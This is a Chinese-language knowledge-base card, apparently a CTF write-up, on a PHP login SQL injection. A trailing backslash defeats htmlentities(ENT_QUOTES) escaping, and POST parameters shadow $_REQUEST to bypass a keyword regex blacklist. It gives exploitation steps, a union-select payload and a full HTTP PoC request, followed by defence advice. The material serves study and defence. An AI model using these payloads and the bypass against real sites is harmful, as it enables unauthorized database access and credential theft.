---
id: web-generic-sqli-htmlentities-ent-quotes-backslash-swallow-request-post-shadow
title: 登录处 clean() 用 htmlentities(ENT_QUOTES) 只转引号不转反斜杠：username 结尾单个反斜杠吞掉闭合引号让 password 变成 union 注入点；$_REQUEST 按 GPCS 被 POST 同名参数覆盖，绕过作用在 $_REQUEST 上的 SQL 关键字正则黑名单
type: scenario
domain: web
path: web/generic/sqli
technique: htmlentities-ent-quotes-backslash-swallow-login-union-request-post-shadow
tags:
- php
- sqli
- code-audit
- htmlentities
- ent-quotes
- backslash
- request-order
- variables-order
- superglobal
- post-shadow
- blacklist
- waf-bypass
- union
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1424
  verified_at: '2026-12-20T13:00:19+08:00'
  notes: 已对照原文与图 18–28 核对；clean() 的 htmlentities(ENT_QUOTES)、反斜杠吞引号、$_REQUEST 正则黑名单、variables_order=GPCS 下 POST 覆盖 $_REQUEST 而业务读 $_GET 均与原文/截图一致
url: /docs/web/generic/sqli/web-generic-sqli-htmlentities-ent-quotes-backslash-swallow-request-post-shadow/
draft: false
kb_aliases:
- htmlentities ENT_QUOTES 反斜杠绕过
- username 反斜杠吞引号
- password union 注入
- $_REQUEST 被 POST 同名参数覆盖
- variables_order GPCS
- POST 参数遮蔽 $_REQUEST
- 正则黑名单 preg_match 绕过
- 登录处 clean 函数绕过
---

## 一句话结论

登录页把 `$_GET['username']`、`$_GET['password']` 过 `clean()`（`if(get_magic_quotes_gpc()) stripslashes($str); return htmlentities($str, ENT_QUOTES);`）后拼进 `'SELECT * FROM ctf.users WHERE name=\''.$username.'\' AND pass=\''.$password.'\';'`。`htmlentities(ENT_QUOTES)` 只把引号变成实体、**不处理反斜杠**：username 提交单个 `\` 时 SQL 成为 `name='\' AND pass='...'`，反斜杠转义掉 username 后的闭合单引号，字符串字面量一直延续到 password 的起始引号才闭合，password 的内容直接落在 SQL 语法位置，可 ` union select 1,flag,3,4 from ctf.users#`。页面对 `$_REQUEST` 上的 `username/password` 做 `preg_match("/(?:\w*)\W*?[a-z].*(R|ELECT|OIN|NTO|HERE|NION)/i", ...)`，命中即 `die("Attack detected!!!")` 拦截 union/select/where 等；利用 PHP 默认 `variables_order = "GPCS"` 下 `$_REQUEST` 里 POST 同名参数覆盖 GET 的特性：GET 放注入载荷、POST 放 `username=0&password=1`，过滤看到 POST 的无害值，业务读 `$_GET` 仍拿到注入载荷，黑名单整体绕过。

## 原理

- **源码结构**（原文截图）：文件开头对 `$_REQUEST['username']` 和 `$_REQUEST['password']` 各做一次 `preg_match("/(?:\w*)\W*?[a-z].*(R|ELECT|OIN|NTO|HERE|NION)/i", ...)`，命中 `die("Attack detected!!!");`；随后
  ```php
  function clean($str){
      if(get_magic_quotes_gpc()){ $str=stripslashes($str); }
      return htmlentities($str, ENT_QUOTES);
  }
  $username = @clean((string)$_GET['username']);
  $password = @clean((string)$_GET['password']);
  $query='SELECT * FROM ctf.users WHERE name=\''.$username.'\' AND pass=\''.$password.'\';';
  $result=mysql_query($query);
  while($row = mysql_fetch_array($result)){ echo "<tr><td>".$row['name']."</td></tr>"; }
  ```
- **htmlentities(ENT_QUOTES) 的盲区**：它把 `'` → `&#039;`、`"` → `&quot;`，但反斜杠 `\` 不是 HTML 特殊字符，原样保留；`get_magic_quotes_gpc()` 在 PHP 5.4+ 恒为 false，也不会触发 `stripslashes()` 清掉反斜杠。
- **反斜杠吞引号**：查询模板是 `name='$username' AND pass='$password'`。username 取单个 `\` 时变成 `name='\' AND pass='`：MySQL 字符串字面量里 `\'` 是字面单引号，字符串没有在 username 后结束，` AND pass=` 被吞进 name 的字符串，直到 password 前的开引号 `'` 才闭合。于是 password 从引号外开始，等于被原样拼进 SQL。
- **Union 取 flag**：password 传 ` union select 1,flag,3,4 from ctf.users#`，最终语句是 `SELECT * FROM ctf.users WHERE name='\' AND pass=' union select 1,flag,3,4 from ctf.users#';`。前半段 `name='\' AND pass='` 是一个字符串常量（不会命中原表），union 的 `flag` 放在第 2 列——页面输出 `$row['name']`，恰好回显第 2 列；`#` 注释掉模板尾部 `';`。
- **正则黑名单**：`(?:\w*)\W*?[a-z].*(R|ELECT|OIN|NTO|HERE|NION)` 只要输入中含 `R`/`ELECT`/`OIN`/`NTO`/`HERE`/`NION` 任一子串（不区分大小写）就命中，所以 `union`（含 NION）、`select`（含 ELECT）、`where`（含 HERE）、`into`（含 NTO）全被挡。但它检查的是 `$_REQUEST`，业务拼接用的是 `$_GET`。
- **$_REQUEST 的覆盖顺序**：`php.ini` 默认 `variables_order = "GPCS"`（`request_order` 默认 `GP`），`$_REQUEST` 先并入 GET 再并入 POST，同名键**后到的 POST 覆盖 GET**。请求同时带 GET 的注入载荷与 POST 的 `username=0&password=1` 时：过滤读 `$_REQUEST` 得到的是 POST 的 `0`/`1`（不含关键字，放行），业务读 `$_GET` 仍是原始载荷。
- **为什么成立**：① 转义只处理引号字符、不懂 MySQL 的反斜杠转义语义，一个反斜杠就把引号转义体系整体反转；② 过滤与业务读的不是同一个超全局，POST 同名参数让二者看到不同的值。

## 触发条件

- 登录/查询处用 `htmlentities($v, ENT_QUOTES)` 或 `htmlspecialchars($v, ENT_QUOTES)` 处理参数（引号被实体化）但没有处理反斜杠，且 `get_magic_quotes_gpc()` 为 false（PHP 5.4+）。
- SQL 形如 `WHERE name='$username' AND pass='$password'` 的两个单引号参数相邻拼接，反斜杠能原样进入。
- 存在基于 `$_REQUEST` 的黑名单/正则过滤，而业务逻辑用 `$_GET` 取同名参数。
- `variables_order`/`request_order` 为默认 `GPCS`/`GP`（POST 在 GET 之后合并进 `$_REQUEST`）；数据库为 MySQL 默认反斜杠转义模式。

## 利用步骤

1. 先验证反斜杠：`username=\`、`password=` 空，页面/回显 SQL 变成 `name='\' AND pass=''`，确认闭合引号被吞。
2. 在 password 构造 union：` union select 1,flag,3,4 from ctf.users#`（`#` 用 `%23`；列数按目标表列序，第 2 列会被 `$row['name']` 回显）。
3. 直接 GET 会被 `$_REQUEST` 上的正则拦截（`Attack detected!!!`），改为 GET 带载荷 + POST 带同名无害值：`username=0&password=1`（POST 覆盖 `$_REQUEST`，过滤放行）。
4. 发送后业务用 `$_GET` 拼出 `... name='\' AND pass=' union select 1,flag,3,4 from ctf.users#';`，回显第 2 列即 flag。

## PoC

```http
GET /index.php?username=\&password=%20union%20select%201,flag,3,4%20from%20ctf.users%23
Content-Type: application/x-www-form-urlencoded

username=0&password=1
```

（等价于 Burp 中 URL 带 `username=\&password= union select 1,flag,3,4 from ctf.users%23`，同时勾选 Post data 发 `username=0&password=1`。）

## 变体与关联

- 黑名单正则也可正面绕（原文称“可以正面硬刚”，未展开）；本文的要点是 `$_REQUEST` 与 `$_GET` 的取值错位。
- 若 `request_order`/`variables_order` 去掉 `P`（如只含 `G`），POST 不能覆盖 `$_REQUEST`，该遮蔽法失效，只能回到硬绕正则。
- 关联卡：`web-generic-sqli-insert-adjacent-params-backslash-quote-swallow`（同为 ENT_QUOTES 不转反斜杠 + 反斜杠吞引号，INSERT 相邻两列参数、`/* */` 跨参数注释的版本）；`web-php-request-order-post-shadow-request-filter-get-bypass`（`$_REQUEST` 过滤 vs `$_GET` 业务 + POST 同名遮蔽的通用机制）；`web-generic-sqli-case-sensitive-blacklist-backslash-blind-ascii`（反斜杠吞引号让 password 成为注入点 + 黑名单大小写绕过，布尔盲注版）。

## 检测与防御

- 使用预处理语句（PDO/mysqli prepare）；若必须转义，用 `mysqli_real_escape_string`/`addslashes` 等针对 SQL 的转义，而不是 `htmlentities`。
- 黑名单必须作用于业务实际读取的同一数据源（或直接用参数化）；不要混用 `$_REQUEST` 与 `$_GET/$_POST`。
- `get_magic_quotes_gpc()` 已废弃，`stripslashes` 分支只是遗留兼容代码，不应作为防线。
- 代码审计特征：`htmlentities($x, ENT_QUOTES)` 后直接拼 SQL；`preg_match(..., $_REQUEST[...])` 与 `$_GET[...]` 取值不一致；`name='$u' AND pass='$p'` 相邻单引号拼接。
